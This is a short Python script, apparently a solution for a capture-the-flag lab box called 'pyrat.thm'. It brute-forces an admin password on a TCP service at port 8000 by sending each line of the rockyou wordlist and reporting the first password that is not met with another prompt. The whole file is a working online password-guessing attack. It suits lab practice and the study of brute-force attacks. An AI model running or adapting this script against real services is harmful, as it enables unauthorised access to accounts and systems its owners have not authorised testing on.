import socket
import sys

host = "pyrat.thm"
port = 8000

password_wordlist = "/root/Tools/wordlists/rockyou.txt"

def fuzz_passwords(password_wordlist):
    try:
        with open(password_wordlist, "r") as file:
            for password in file :
                # Clean it up 
                password = password.strip()

                # establish a connestion to the server 
                with socket.socket(socket.AF_INET, socket.SOCK_STREAM) as s:
                    s.connect((host, port))

                    # send asdmin to promt for password 
                    s.sendall(b'admin\n')
                    # Receve the password promt
                    responce = s.recv(1024).decode().strip()

                    if "password" in responce.lower():
                        s.sendall((password + '\n').encode()) 

                    # Responce after entering 
                    responce = s.recv(1024).decode().strip()



                    # Check if the password is correct 

                    if "password" in responce.lower():
                        continue
                    else: 
                     print(f"password is: {password} ")
                    break   
            else:
                print("none receved")
    except FileNotFoundError: 
        print("use a real file")
    except Exception as e: 
        print(f"error {e}")


fuzz_passwords(password_wordlist)






